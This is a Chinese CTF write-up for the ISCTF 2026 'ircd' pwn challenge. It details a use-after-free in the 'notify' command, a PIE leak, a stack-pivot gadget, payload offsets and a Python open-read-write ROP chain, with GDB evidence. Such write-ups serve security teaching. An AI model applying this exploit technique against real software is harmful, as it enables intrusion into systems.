# 小蓝鲨的聊天室 — ISCTF 2026 pwn (ID 90, 1000pt, hard)

## 0. 一页速览

| 项 | 值 |
|---|---|
| 二进制 | `ircd`（55520 B, static-pie, stripped, Full RELRO / NX / PIE / **No canary**）、`imgirc`（59288 B, 同构） |
| 真正入口 | **`ircd` 控制台 `notify` 命令的 UAF**（imgirc 全部路径已判死，见 §7） |
| pre-auth | **无可控写、无泄漏**（gdb 实证：栈 canary 与 `fs:0x28` 相等、缓冲外 723 字节全零、TLS 无预分配对象），见 §7.1 |
| 认证绕过 | imgirc 的 `BAN` 是**真认证代理**（实测能删 ircd 对象），但 `0x16f0` 只放行 62 字母数字 + `-` `_`，`\n\r \t : ;` NUL 全拒 → 注入不成立，见 §7.2 |
| 利用手法 | `watch`/`drop` 制造悬空指针 → `create` 复用 chunk 覆盖回调函数指针 → 栈迁移到可控堆区 → ORW ROP |
| 关键偏移 | `pie = leak + 0x25fe0`、`create_obj = watched + 0x10`、`blob = watched + 0x268`、回调槽 `OBJ+0x7d8` |
| 需要的 syscall | `open(2)` / `read(0)` / `write(1)` / `close(3)` / `exit(60)` —— **全部在 seccomp 白名单内** |
| 本地复现 | `python3 exp.py --local --attempts 20` → 20/20 出 `ISCTF{localtest}` |
| 远程用法 | 先 `python3 exp.py --probe --remote HOST PORT` 判定，再 `python3 exp.py --remote HOST PORT --token <32hex>` |

---

## 1. 题目材料与架构

附件 3 个文件，无 Dockerfile、无启动脚本、无 env 文件：

```
HelloMyFriend/ircd    55520 B  mode 0666
HelloMyFriend/imgirc  59288 B  mode 0666
HelloMyFriend/flag       16 B  mode 0600   →  ISCTF{localtest}
```

两个都是 GCC Alpine 13.2.1（musl）静态链接的 `pie executable, static-pie linked, stripped`。
**没有 libc 可 ret2libc**，也没有 one_gadget 的余地——只能走 ROP + syscall gadget，或者逻辑漏洞。

### 1.1 谁是谁

```
       玩家 / 攻击者
            │ TCP
            ▼
   ┌──────────────────┐        ┌───────────────────────────────┐
   │      ircd        │        │           imgirc              │
   │ 0.0.0.0:$IRCD_PORT│◄───────│ 127.0.0.1:$IMGIRC_PORT        │
   │   (默认 4242)     │  token │   (默认 4344)                 │
   │                  │  认证   │                               │
   │  对象库 + 消息队列 │        │  PUTIMG / PING / BAN          │
   │  多线程 (pthread) │        │  串行 accept，不 fork          │
   └──────────────────┘        └───────────────────────────────┘
```

- **`ircd`** 是唯一对外监听的服务（`0.0.0.0`），每个连接 `pthread_create(&t, 0, 0x18b0, fd)` + `pthread_detach`。
- **`imgirc`** 只绑 `127.0.0.1`（main 里 `htonl(0x7f000001)` 是硬编码常量，环境变量只能改端口不能改地址）。它**不是被 ircd 调用**的进程，而是独立服务；它的 `BAN` 分支会**自己读 admin.token** 然后主动连 ircd 发命令。
- 两者之间**只有 TCP + token，没有 fd 传递、没有共享文件、没有 UNIX socket**。这一点决定了远程只需要打 ircd。

### 1.2 环境变量

| 变量 | 作用 | 默认 |
|---|---|---|
| `CHAT_RUNDIR` | 运行目录，token 与 photos 都在下面 | `/run/chatroom` |
| `IRCD_PORT` | ircd 监听端口 | 4242 |
| `IMGIRC_PORT` | imgirc 监听端口 | 4344 |
| `IRCADM_TOKEN` | **token 覆盖**（优先于 urandom） | 无 |

---

## 2. ircd 协议

### 2.1 握手

```
S: ircadm 1.3.2 - seccomp: strict (execve/socket disabled)\r\n
S: admin token: 
C: <32 hex>\r\n
S: object engine ready. type 'help'.\r\nircadm> 
```

认证失败（0x1b2c）：

```asm
1b2c: lea rsi,[rip+...]     # 0xb030 "invalid token\r\n"
      mov edx, 0xf
      call 0x911c            # write(fd, "invalid token\r\n", 15)
      mov edi, ebx
      call 0x9073            # close(fd)
      jmp  0x1b01            # 函数尾声 ret
```

**注意：失败是 close + ret，不是 exit，也不是 close 后 continue。同一个 socket 无法重试。**

### 2.2 命令表

| 命令 | 说明 |
|---|---|
| `create person\|mntner\|aut-num <handle> [key:value ...]` | 分配 0xa60 对象，最多 15 个属性 |
| `show <type> <handle>` | 打印对象 |
| `delete <type> <handle>` | 删除对象 |
| `commit` | 渲染全部对象为 `## name source` + 属性行 |
| `msg <text>` | 往 16 个 slot 之一分配 0xa60 对象，塞文本，装回调指针 |
| `watch <slot>` | 把 slot 指针记到 `fs:-0x88`（"被观察"） |
| `drop <slot>` | 清 `fs:-0x80[slot]` 并 **free 对象** |
| `notify [-v]` | 取出 `fs:-0x88`，**`call qword ptr [obj+0x7d8]`** |
| `help` / `exit` | —— |

### 2.3 对象布局（0xa60 = 2656 字节）

```
+0x000  名字        (16 B,  snprintf "%s" size 0x10)
+0x010  source      (0x40 B, snprintf "%s" size 0x40)
+0x050  DWORD 属性数（上限 15）
+0x054  属性名数组  16 × 0x20
+0x258  属性值数组  16 × 0x80      ← notify 传入的 rdi 就是这个
+0x7d8  值槽 #11  （0x258 + 11*0x80）  ← 被当成【回调函数指针】
+0xa58  next 指针（单向链表，头插，全局头在 0xe528）
```

**`+0x7d8` 就是漏洞的核心：它是属性值数组第 12 格（下标 11），和回调指针共用同一块内存。**

---

## 3. 漏洞：`notify` 的 UAF

### 3.1 三条相关代码（真实反汇编）

**msg — 分配并装回调（0x2626 起）**

```asm
2626: mov edi, 0xa60 ; mov esi, 1 ; call 0x2cff      # alloc(0xa60, 1)
...
2659: lea rdi, [r13+0x258]
      mov esi, 0x580
      lea rdx, [rip+...]        # 0xb0ad "%s"
      mov rcx, r12              # text
      call 0x5595               # snprintf(obj+0x258, 0x580, "%s", text)
2662: mov edx, ebp              # slot index
2665: mov eax, 0x17b0
266c: mov [r13+0x7d8], rax      # ★ 回调指针 = 0x17b0（在 snprintf 之后写，所以 msg 自身安全）
      mov [fs:rbp*8-0x80], r13  # 存 slot 指针
```

**watch — 记录"被观察"指针（0x25e5）**

```asm
25e5: mov rax, fs:-0x80(,rax,8)     # rax = fs:[slot*8-0x80]
25ee: test rax, rax ; je 0x2611     # 空 slot → "message slot empty"
25f3: mov fs:0xffffffffffffff78, rax  # ★ fs-0x88 = obj（另一块 TLS 变量）
```

**drop — 只清 slot，不清 watched（0x2704 起）**

```asm
2733: mov rdi, fs:-0x80(,rax,8)     # 取 slot 指针
2745: movq $0x0, fs:-0x80(,rax,8)   # ★ 清 slot
2752: call 0x2dc6                    # ★ free(obj)
      ...                            # ✗ 完全没有碰 fs-0x88
```

**notify — 解引用悬空指针（0x276e 起）**

```asm
2793: mov rax, fs:0xffffffffffffff78   # ★ rax = 悬空指针
279c: mov esi, ebx                     # rsi = fd
279e: lea rdi, [rax+0x258]             # rdi = obj+0x258（可控区）
27a5: call qword ptr [rax+0x7d8]       # ★ 间接调用被覆盖的指针
```

### 3.2 利用原语

```
msg X            → malloc(0xa60)，obj+0x7d8 = 0x17b0，fs:[0]=obj
watch 0          → fs-0x88 = obj
drop 0           → fs:[0]=0，free(obj)      ← fs-0x88 仍然指着这块已释放内存
create person p1 a0:... a1:... ... a11:...  ← 复用同一 chunk
notify           → call [obj+0x7d8]         ← 我们写的值
```

三个要点：
1. **`drop` 后 `fs-0x88` 不失效**，是标准的 use-after-free。
2. **`create` 正好复用这块 chunk**（同 size 0xa60）。实测 `create` 拿到的对象比 `msg` 的高 **0x10**（musl chunk 头部差异，两条不同的 `alloc` 调用路径：msg 是 `alloc(0xa60,1)`、create 是 `alloc(1,0xa60)`），所以：
   ```
   create_obj = watched + 0x10
   blob_base  = create_obj + 0x258 = watched + 0x268
   notify 的 rdi = watched + 0x258 = blob_base - 0x10
   ```
3. **第 12 个属性（下标 11）的值槽就是 `create_obj+0x7d8`**，单次最多写 0x80 字节（`hex:` 前缀原始串 ≤ 0x100 → 解码后 ≤ 0x80）。
   **槽位由属性出现顺序决定，与属性名字无关。**

---

## 4. 利用链

### 4.1 为什么必须先做栈迁移

`notify` 调用点只有两个寄存器可控：

| 寄存器 | 值 | 可控性 |
|---|---|---|
| `rdi` | `obj+0x258` | **完全可控**（0x580 字节属性值区，全是我们写的） |
| `rsi` | `fd`（连接 socket，实测 4） | 确定 |
| `rdx` | **恒为 0x21 (33)** | GDB 多次断点验证，稳定 |
| `rax` | `obj` | 我们知道（leak） |
| `rcx` / `r8` / `r9` / `rsp` | 垃圾 | 无 |

`rdi` 指向我们自己的数据 —— 这不是巧合，而是唯一的落脚点。找一个以 `rdi` 为基址的栈迁移 gadget：

```asm
0x4d98: 48 8b 67 30      mov rsp, qword ptr [rdi+0x30]
        ff 67 38         jmp qword ptr [rdi+0x38]
```

`[rdi+0x30]` 和 `[rdi+0x38]` 都在我们的可控区里 → **新 rsp 和第一跳地址都归我们指挥**。

（另测：`mov rsp,rdi`(48 89 fc)、`xchg rsp,rdi`(48 87 fc)、`push rdi;pop rsp`(57 5c)、`lea rsp,[rdi+i8]`(48 8d 67)、`mov rsp,rax`、`xchg rsp,rax`、`leave;ret`(c9 c3) 在这个二进制里**全部为 0 命中**，`0x4d98` 是唯一可用的栈迁移。）

### 4.2 seccomp 白名单：只有 `open(2)`，没有 `openat(257)`

不能想当然。这是把 BPF 数据表（`.rodata 0xb600`，38 个 dword）直接 dump 出来核对的：

```
0 read      1 write     2 open      3 close     7 poll      8 lseek
9 mmap      10 mprotect 11 munmap   12 brk      13 rt_sigaction
14 rt_sigprocmask       15 rt_sigreturn         16 ioctl    19 readv
20 writev   25 mremap   28 madvise  32 dup      33 dup2     35 nanosleep
39 getpid   43 accept   48 shutdown 56 clone    60 exit     72 fcntl
158 arch_prctl          186 gettid  202 futex   218 set_tid_address
228 clock_gettime       231 exit_group          273 set_robust_list
288 accept4             292 dup3    318 getrandom           334 rseq
```

| 检查项 | 结果 |
|---|---|
| `execve(59)` | ✗ 不在名单（所以只能 ORW，不能 getshell） |
| `socket(41)` / `connect(42)` | ✗ 不在名单 |
| `openat(257)` | ✗ 不在名单 → **`openat` 用不了** |
| `open(2)` | ✓ **在名单里** |
| `read(0)` / `write(1)` / `close(3)` / `exit(60)` | ✓ 全在 |

响应头那句 `seccomp: strict (execve/socket disabled)` 只是文案，真正的约束是这张 38 条白名单。**`open` 能用是整条链成立的前提。**

### 4.3 gadget 家底（全部逐字节复核过）

```python
PIVOT   = 0x4d98   # mov rsp,[rdi+0x30] ; jmp [rdi+0x38]   48 8b 67 30 ff 67 38
POP_RDI = 0x12b9   # pop rdi ; ret                          5f c3
POP_RSI = 0x5332   # pop rsi ; ret                          5e c3
POP_RAX = 0x1001   # pop rax ; ret                          58 c3
SYSCALL = 0x8f5b   # syscall ; ret                          0f 05 c3
```

**这个二进制缺得离谱**，这几样一个都没有：

| 缺什么 | 字节特征 | 命中 |
|---|---|---|
| `pop rdx ; ret` | `5a c3` | **0** |
| `pop rcx ; ret` | `59 c3` | **0** |
| `xor edx,edx ; ret` | `31 d2 c3` | **0** |
| `mov rdi,rax ; ret` | `48 89 c7 c3` | **0** |
| `mov edi,eax ; ret` | `89 c7 c3` | **0** |
| `xchg rax,rdi` | `48 97` | **0** |
| `push rax ; pop rdi` | `50 5f` | **0** |
| `mov rdi,rbx/rsi/r12/r15 ; ret` | —— | **全 0** |

`89 df`（`mov edi,ebx`）在全二进制里有 15+ 处，**每一处后面都跟的是 `e8`(call) 或 `be`/`31`，无一以 `c3` 结尾**。

只有 `mov [rdi],rax ; ret`（`48 89 07 c3`）有 7 处（0x572e 等），但**把 fd 写进内存之后没有任何 gadget 能把它再读进 `rdi`** —— 单向的死路。

### 4.4 破局：`close(0)` + `open()` ⇒ fd 必然是 0

既然拿不到 `mov rdi,rax`，就别让 fd 出现在 `rax` 里。

**`open` 返回的是"当前最小的空闲 fd"。链的第一条 syscall 先 `close(0)`，那么 `open` 必然返回 0。**

于是整条链上所有 fd 都是编译期常量，`pop rdi` 就够用了：

```asm
close(0)                ; 释放 fd 0
open(path, O_RDONLY)    ; 必然返回 0
read(0, buf, rdx)       ; rdx = 0x21（notify 现场残留）
write(sockfd, buf, rdx) ; sockfd = 4（连接 socket）
exit(60)
```

`rdx` 也不用设了 —— GDB 在 `0x27a5` 断点实测 `rdx` 恒为 `0x21`(33)，33 字节足够装下 flag。

三条腿（`close(0)` 定 fd、`rdx` 复用、`rdi` 作栈迁移支点）互相补位，把 gadget 的残缺全部绕过去了。

### 4.5 payload 布局

```
watched + 0x000  ┐
watched + 0x010  │ create 对象头（名字/source/属性数/属性名）
watched + 0x258  ┼─► notify 传入的 rdi = B - 0x10
watched + 0x268  ┴─► B = blob 起点（属性值区，0x580 B，全可控）

blob 内布局：
  blob[0x000:0x030]  = 前几个属性值（无害填充，给 [rdi+0x00..0x2f] 兜底）
  blob[0x020]        = p64(newrsp)          ← [rdi+0x30] → 新栈顶 = B + 0x80
  blob[0x028]        = p64(pie+POP_RDI)     ← [rdi+0x38] → 第一跳
  blob[0x080]起       = ROP 链（gadget 与参数平铺）
  blob[0x500]        = path 字符串（紧跟链尾）
  blob[0x570]        = p64(pie+PIVOT)       ← 覆盖 [watched+0x7d8]
```

`blob[0x570]` 这个偏移必须精确：

```
回调槽在 watched + 0x7d8
blob 基址是 watched + 0x268
⇒ blob 内偏移 = 0x7d8 - 0x268 = 0x570
```

**这是我最初反复失败的地方** —— 我按 `OBJ_CB - OBJ_VALS = 0x580` 写，忘了还有 `CREATE_DELTA = 0x10`，偏了 0x10 就完全覆盖不到，GDB 里看到的就是 `[rax+0x7d8] = 0` 然后 `rip = 0`。

链内容（栈迁移后 `rsp = B+0x80`，`rip = POP_RDI`，所以 `chain[0]` 是 `pop rdi` 的**参数**而不是 gadget）：

```python
chain = [0,                          # pop rdi 的参数 → close(0)
         POP_RAX, SYS_CLOSE, SYSCALL,
         POP_RDI, path_addr,         # open 的路径
         POP_RSI, 0,                 # O_RDONLY
         POP_RAX, SYS_OPEN, SYSCALL,
         POP_RDI, 0,                 # read 的 fd（open 必返回 0）
         POP_RSI, buf_addr,          # 读缓冲
         POP_RAX, SYS_READ, SYSCALL,
         POP_RDI, fd, POP_RAX, SYS_WRITE, SYSCALL,   # fd ∈ {4,5}
         POP_RAX, SYS_EXIT, SYSCALL]
```

`write` 多写几个 fd（4、5，必要时 6、7）是因为远程环境里 socket fd 未必是 4 —— 多写几个只是浪费几个 syscall，不影响正确性。

### 4.6 属性命令行构造

`ircd` 读行缓冲上限 **0x3fe (1022)**，超过的部分走 `0x1aae` 被整段丢弃（`ebx=0x1001` 循环读到 `\n` 为止），命令就废了。所以命令行必须压住：

```python
LINE_LIMIT  = 1020
CMD_PREFIX  = 'create person p1 '
ATTR_BUDGET = LINE_LIMIT - len(CMD_PREFIX)     # 998
```

11 个属性，按顺序：

```
a0:hex:<128 hex>      ← blob[0x000:0x080]（含 [rdi+0x30]/[rdi+0x38]）
a1:hex:<128 hex>      ← blob[0x080:0x100]  链开头
a2..a9:x              ← 占位（只写 'x'，占 1 个属性计数，不占长度）
a10:hex:<192 hex>     ← blob[0x500:0x580]  path + 终点 + 回调槽
```

`a10` 的 0x80 字节装 `blob[0x500:0x580]`，正好把 `blob[0x570]`（回调槽）包进去。这是把"长度预算"和"槽位固定"两个约束同时满足的唯一排法。

如果链太长，`build_create()` 会自动删减 `write_fds` 的个数重试，永远不会发出超长命令行。

---

## 5. 泄漏：`pie_base` 怎么来的

`notify -v` 走这条：

```asm
276e: test rdx,rdx ; je 0x287a      # 无 watched → "no watched message"
...
287a: lea rsi,[rip+...]              # 0xb1c5 "watch=%p\r\n"
      mov rdx, [fs-0x88]
      call 0x5078                     # fprintf(fd, "watch=%p\r\n", obj)
```

**一行 `%p` 同时给出堆地址和（通过固定偏移）PIE 基址。**

实测 6 次独立运行（ASLR 开启）：

```
leak=0x74d89193e020  base=0x74d891964000   leak-base = -0x25fe0
leak=0x7a9b27a42020  base=0x7a9b27a68000   leak-base = -0x25fe0
leak=0x7ed1d3142020  base=0x7ed1d3168000   leak-base = -0x25fe0
leak=0x7579c6fa0020  base=0x7579c6fc6000   leak-base = -0x25fe0
leak=0x75b817bb5020  base=0x75b817bdb000   leak-base = -0x25fe0
leak=0x7656c30b5020  base=0x7656c30db000   leak-base = -0x25fe0
distinct offsets: [-155616]
```

```python
pie_base = watched + 0x25fe0
```

这是一块 musl 为大分配单独 mmap 出来的匿名段（`0xa60` 的 chunk 走 mmap 而非 brk arena），它和 ircd 主映射的相对位置由 musl 的 mmap 布局决定，在本环境下恒定。泄漏对象地址末 3 位恒为 `0x020`。

拿到 `pie_base` 之后所有 gadget 都是 `pie_base + static_vaddr` —— 因为前三段 LOAD 是**恒等映射**：

```
LOAD  off 0x0000  vaddr 0x0000  filesz 0x0558
LOAD  off 0x1000  vaddr 0x1000  filesz 0x98f3   ← .text，vaddr == file off
LOAD  off 0xb000  vaddr 0xb000  filesz 0x1510   ← .rodata，vaddr == file off
LOAD  off 0xce20  vaddr 0xde20  filesz 0x03f8   ← .data，这里才有 +0x1000
```

---

## 6. token 的三种来源

要发 `create`/`msg`/`watch`/`drop`/`notify` 必须过 token 认证。token 的初始化（main 0x1030 起）按这个优先级：

```
1) $CHAT_RUNDIR/admin.token    （默认 /run/chatroom/admin.token）
   open(O_RDONLY) + read(fd, 0xe4a0, 0x20)
   └─ 读满正好 0x20 字节 → 采用文件内容，[0xe4c0]=0 截断
      失败 ─┐
2) getenv("IRCADM_TOKEN")      ─────┴─► strlen(env) ≤ 0x40 → snprintf(0xe4a0,0x41,"%s",env)
   失败 ─┐
3) open("/dev/urandom") + read 0x10 B → 逐字节 sprintf("%02x") 展开成 32 字符
```

所以远程 token **只有两种可能**：
- 容器里存在 `<CHAT_RUNDIR>/admin.token`（启动时就会写，`[ircd] admin token written to %s`）；
- 平台设了 `IRCADM_TOKEN` 环境变量。

**它不可能从二进制里推出来** —— 二进制里只有格式串（`/run/chatroom`、`CHAT_RUNDIR`、`%s/admin.token`、`IRCADM_TOKEN`、`/dev/urandom`、`%02x`、`IRCD_PORT`），没有任何硬编码 token。附件 zip 里也只有三个文件，没有 Dockerfile / run.sh / env。

> **注意**：认证失败走 `send("invalid token") + close + ret`，同一 socket 无法重试；`strcmp`（0x79da）是普通逐字节 `sub eax,edx`，无短路时序可用，逐字节爆破也不成立。**token 必须由平台侧提供。**

---

## 7. pre-auth 攻击面与 imgirc 认证绕过

这一节回答两个问题：**认证之前我们能不能动手？认证之后有没有不靠 token 的第二条路？**

答案都是「不能」，但论证过程里挖出了两个真结论：**imgirc 确实能替我们完成认证**（只是它自己的输入校验把所有注入口堵死了），以及 **musl 的 canary 低字节不是 0**（这会让一个常见的 gdb 判据失效）。

### 7.1 pre-auth：gdb 实证「无可控写、无泄漏」

GDB 用 `--args ./ircd` 启动（不是 attach —— 本机 `ptrace_scope` 不允许 attach，见 §9.5），断三个点：
`BASE+0x18b0`（每连接 handler 入口）、`BASE+0x196e`（token 读完、即将 `strcmp`）、`BASE+0x1b2c`（拒绝分支）。
客户端发 **300 个 `X` + `\n`**（远超正常 token 长度 32，但没到 0x3fe 上限）。

**(A) handler 入口 —— 在我们发出任何一个字节之前**

```
===== [A] handler 0x18b0 ENTRY — before we send a single byte =====
  BASE=0x7ffff7fef000  fs_base=0x7ffff7fe7f38
  msg slots (fs-0x80..) nonzero: NONE (all empty)
  watched ptr fs-0x88 = 0x0
```

→ **未认证时 TLS 里 16 个 msg slot 全为空、`watched` 指针为 0。** 没有任何已分配的 0xa60 对象可供复用。
UAF 链要求「先有 msg 对象、再 drop 释放、再 create 复用」，这三步全在认证之后，所以「未认证但已分配的对象」这一挖法不成立。

**(B) token 读完、即将 strcmp**

```
===== [B] 0x196e — token fully read, about to strcmp =====
  buffer len=1024, first NUL at buf[0x12c]
  buf[0:8]=b'XXXXXXXX'  buf[0x12c-8:0x12c]=b'XXXXXXXX'
  after terminator: 723 bytes, all zero = True
  canary @rsp+0x8c8 = 0xb71b6c2bbcfe005f
  [rsp+0x4bf] (truncation terminator slot) = 0000000000000000
```

- 我们发的 300 字节**只落在 `buf[0:300]`**，`buf[300]` 被写成 `0x00`（`0x1951` 的 `mov BYTE [rsp+rax+0xc0],0`）；
- 终止符之后 **723 字节全为 0**，说明没有把任何东西写到缓冲之外；
- `[rsp+0x4bf]`（截断分支的终止符槽）仍是 0 —— 本次没走截断路径，即使走了也只写这一个字节（距 canary `0x8c8-0x4bf = 0x409`）。

**(C) 拒绝分支 0x1b2c**

```
===== [C] 0x1b2c — about to send "invalid token" =====
  canary @rsp+0x8c8 = 0xb71b6c2bbcfe005f   master fs:0x28 = 0xb71b6c2bbcfe005f   EQUAL = True
  (musl canary low byte is NOT necessarily 0: observed 0x5f)
  rdi=0x7ffff7fe7540 rsi=0x7ffff7ffd4a0 rdx=0x64
```

栈 canary 与 `fs:0x28` 主值**逐位相等** → 拒绝路径上栈帧完好。

> ⚠️ **musl 的 canary 低字节不是 0**（本次实测 `0x5f`，前一次 `0x2c`）。glibc 的"LSB 必须为 0x00"判据在 musl 上不成立，别拿它当"canary 被破坏"的依据 —— 要判就直接和 `fs:0x28` 比。

`0x1b2c` 处的完整反汇编也确认了它就是拒绝路径（`0xb030` 全二进制只有这一个引用）：

```asm
1b2c: mov ebx, [rsp+0x18]        ; fd
1b30: mov edx, 0xf               ; 15
1b35: lea rsi, [rip+0x94f4]      ; 0xb030 = "invalid token"
1b3c: mov edi, ebx
1b3e: call 0x911c                ; write(fd, "invalid token", 15)
1b43: mov edi, ebx
1b45: call 0x9073                ; close(fd)
1b4a: jmp  0x1b01                ; 函数尾声 ret
```

以及分派点：

```asm
196e: lea rdi, [rsp+0xc0]        ; 我们的输入
1976: lea rsi, [rip+0xcb23]      ; 0xe4a0 = 真 token
197d: call 0x79da                ; strcmp
1982: test eax, eax
1984: jne  0x1b2c                ; 不等 → 拒绝
```

**结论（一句话）**：**pre-auth 既不存在任意写，也不存在只读泄漏。** token 阶段的全部内存访问是「逐字节写 `[rsp+0xc0+idx]`，idx ≤ 0x3fe；终止符 `[rsp+0x4bf]`」+ 「`strcmp` 读两块缓冲」，没有任何越界、没有指针被覆写、没有信息回显。

### 7.2 imgirc 的 `BAN` 确实替我们认证 —— 但注入不成立

`imgirc` 的 `BAN <name>` 分支（`0x1b10`）自己读 `admin.token`，然后主动连 `127.0.0.1:$IRCD_PORT`、等 `"admin token: "` 提示、把命令串写进去：

```asm
1b10: lea rbp, [rsp+0x264]        ; name
1b18: mov rdi, rbp
1b1b: call 0x16f0                 ; ★ 名字校验（与 PUTIMG 共用同一套）
1b20: test eax, eax
1b22: je   0x1af4                 ; 不合法 → "400 bad request"
1b38: lea rcx, [rip+0xe561]       ; 0x100a0 = 内存里的 admin token
1b47: push rbp
1b48: lea rdx, [rip+0xa6a1]       ; 0xc1f0 = "%s\ndelete person %s\ndelete mntner %s\ndelete aut-num %s\nexit\n"
1b4f: call 0x49bf                 ; snprintf(dst, 0xa0, fmt, token, name, name, name, name)
1b57: call 0x1770                 ; → 连 ircd、认证、把命令串写进去
```

**它真的会执行**（端到端实测，本地同时起 ircd + imgirc）：

```
create person victim  -> b'created person victim'
show person victim    -> b'## person victim\r\nk:  1\r\nsource:  IRC\r\nircadm> '
imgirc BAN victim     -> b'200 OK'
show person victim    -> b'not found\r\nircadm> '        ← ★ 真的被删了
```

也就是说 imgirc 是一个**已认证的命令代理**。如果 `name` 能带换行，`BAN "x\r\ndelete person y"` 就是认证绕过。

**但 `0x16f0` 把口子堵死了。** 全字符集扫描（0x01..0xff 逐字节实测，`BAN a<byte>a`）：

```
accepted total = 64 bytes
accepted ALNUM  = 62            (0-9 A-Z a-z 全部通过，0 个被拒)
accepted SPECIAL(non-alnum) = 0x2d('-') 0x5f('_')
alnum REJECTED  = none
INJECTION-CAPABLE bytes accepted = NONE
```

`\n`(0x0a)、`\r`(0x0d)、空格(0x20)、`:`(0x3a)、`;`(0x3b)、`\t`(0x09)、NUL 全部被拒。实测注入尝试：

```
BAN b'x\ndelete person victim2' -> b'200 OK'
```

`200 OK` 是假象：`\n` 在 imgirc 的读行阶段就被当成行终止符，`0x16f0` 只看到名字 `x`（合法），后半句 `delete person victim2` 变成下一条独立命令 → `400 unknown command`，什么都没删。

**结论**：**imgirc 的 `BAN` 是认证代理，但只能发 `delete person|mntner|aut-num <1..32 位 [0-9A-Za-z_-]>`。** 这条原语本身干净 —— `delete` 的解链是标准的：

```asm
22e3: lea  rbp, [rbx+0xa58]      ; rbp = &prev->next
22ea: mov  rbx, [rbx+0xa58]      ; rbx = prev->next
...
26a9: mov  r13, rbx              ; 命中节点
26b0: mov  rax, [r13+0xa58]      ; rax = node->next
26ba: mov  [rbp+0x0], rax        ; ★ prev->next = node->next（正确解链）
26be: call 0x2dc6                ; free(node)
```

链表指针先被正确改写再 `free`，没有 UAF、没有 double free、没有可复用的悬空节点。

### 7.3 imgirc 协议

```
PING                          → "200 PONG\n"（9 字节）
PUTIMG <name> <len>\n + <len> 字节数据   → "200 <hex>.bmp\n" / 各种 4xx 5xx
BAN <name>                    → "200 OK\n" / "500 ircd unreachable\n"
```

`main`（0x1010）是**串行 accept + 同步处理**（`accept` → `call 0x1930` → `close` → 循环），**没有 fork**。之前以为每个连接 fork 是误读。

### 7.4 路径穿越不成立

`0x16f0` 是名字校验（完整反汇编）：

```asm
16f4: call 0x6fe8            # strlen
16fb: lea rcx, [rax-1]
16ff: cmp rcx, 0x1f
1703: ja  0x1753             # 长度 1..32，否则 return 0
1705: movabs rsi, 0xfffbffffffffe006   # 字符位图
1739: movzbl (%rdi), %ecx
173e: and $0xffffffdf, %edx  # 大小写折叠
1741: sub $0x41, %edx ; cmp $0x19, %dl ; jbe 0x1730   # A-Za-z 通过
1749: sub $0x2d, %ecx ; cmp $0x32, %cl ; jbe 0x1720
1720: bt %rcx, %rsi ; jb 0x1751                       # 位图允许才通过
1751: xor %edx, %edx        # return 0
1760: mov $0x1, %edx        # return 1
```

- 长度强制 **1..32**；
- 字符集 = 字母 + `c-0x2d ∈ [0,0x32]` 且位图允许的符号；
- `\n`(0x0a)、`/`(0x2f)、`.`(0x2e) 全部落到"位图不允许 → `jb 0x1751` 失败"。

**`../` 直接不成立。**

而且 `%s/%s.bmp`（0xc0e6）里的第二个 `%s` 不是用户提供的名字，而是 `/dev/urandom` 取的 **16 字节随机数的 32 位 hex**：

```asm
2038: open("/dev/urandom", 0)
204f: read(fd, rsp+0x60, 0x10)          # 必须读满 16 字节
2090: 循环 16 次 sprintf(r12, "%02x", byte)   # → 32 字符 hex
20cc: snprintf(rsp+0x120, 0x140, "%s/%s.bmp", photos_path, hex)
```

文件名不可预测、不可控 → **既不能穿越，也不能指定写入目标。**

### 7.5 记录数组 OOB：不可达

`0x1cfb` 处有个可疑的写法：

```asm
1ce6: cmp DWORD [rsp+0x8], 0x3f ; jg 0x1988    # count > 63 丢弃
1cfb: rdi = 0xf1a0 + count*0x28                # &records[count]
      snprintf(rdi, 0x21, "%s", name)          # 写 33 字节名字
1d33: mov DWORD [0xf1a0+idx*0x28+0x24], 1
      [0xf184] += 1                            # count 无上限自增
```

乍看是"count 无上限 + 越界写 .bss"。但这条路径被 `0x1c12: call 0x43dd` 的返回值短路：

```asm
1c12: call 0x43dd
1c17: mov r12d, eax
1c1a: test eax, eax
1c1c: je   0x1d60        # ← 实测量恒走这条
```

GDB 断在 `base+0x1c17` 实测：`eax = 0`，**恒定**。`0x43dd` 是 musl 的 `exit`/`__stdio_exit` 家族清理代码（不是 fork，也不是 socketpair），在这个上下文里永远返回 0。**整条分支不可达。**

### 7.6 其它可疑点

| 位置 | 现象 | 结论 |
|---|---|---|
| `0x1d60` | `snprintf(malloc(0xa0), 0xa0, "%s\ndelete person %s...", token, name×4)` | **死代码**，返回值从未被使用，后面 rbx 直接复用 |
| `0x2021` | `imul eax,r13d` + `movzx eax,ax` → `w*h` **截断到 16 位**，`cmp r10d,eax` 只校验 `(w*h)&0xffff` | 校验确实可绕过，但后续像素循环只读 `min(w,128) × min(h,128)` 字节，写 `h*rowsize` 堆缓冲，**读写都在界内，无 OOB** |
| `0x2100` | BMP 头宽高只写低 1 字节（`byte [rsp+0xb2]=r8b`），且 `cmova` clamp 到 0x80 | 只影响输出文件内容，不是内存问题 |
| `0x1e78` | `chunklen = 0xfffffff8` 时 `test rdx,rdx; je 0x1f11` 跳过 CRC | 跳过 CRC 后 `edx=-1`，`not` 后要求 CRC 字段为 0 → 可绕过校验，但仍无内存破坏 |
| `0x1a58` | 命令超 0xffe 时 `mov BYTE [rsp+0x125f], 0` | 只截断，终止符在缓冲内 |
| `0x2253` | `write(fd, bmp_header, 0x36)` + `write(fd, pixelbuf, r14)` | 长度都来自 clamp 后的尺寸，对齐检查 `cmp r12,r14` |

**结论：imgirc 的攻击面全部判死。远程只需要打 ircd。**

---

## 8. 复现

### 8.0 先探路：`--probe`（30 秒判定该走哪条路）

拿到任何实例先跑这个，不发任何利用数据：

```bash
python3 exp.py --probe --remote <HOST> <PORT> [--imgirc <IH> <IP>]
```

它按顺序打印四段结论：

| 段 | 内容 | 判读 |
|---|---|---|
| `[1] banner timing` | 静默首字节耗时 vs 先发数据首字节耗时 | 差距悬殊（本地 ~0s，平台 ~25s）说明中间有代理缓冲 → **`login()` 必须先发 token 再读 banner** |
| `[2] reject semantics` | 错 token 后 `reply` / 长度 / 是否 EOF / EOF 后还能不能写 | `close` 后 `read` 得 EOF，说明是真关，同一 socket 无法重试 → 每次尝试要新连接 |
| `[3] token length handling` | 300 / 1022 / 2000 字节 token 的响应 | 全部 `invalid token` → 无截断异状、无溢出迹象 |
| `[4] imgirc BAN injection` | 0x21–0xff 字符集扫描 + 注入 payload | `injectable bytes accepted = NONE` → 无注入，别在 imgirc 上耗时间 |

本地实测输出（同时起了 ircd + imgirc）：

```
[probe] target 127.0.0.1:39701

[1] banner timing
  silent: first byte after           0.00s (70B)
  send-first: first byte after       0.00s (57B)

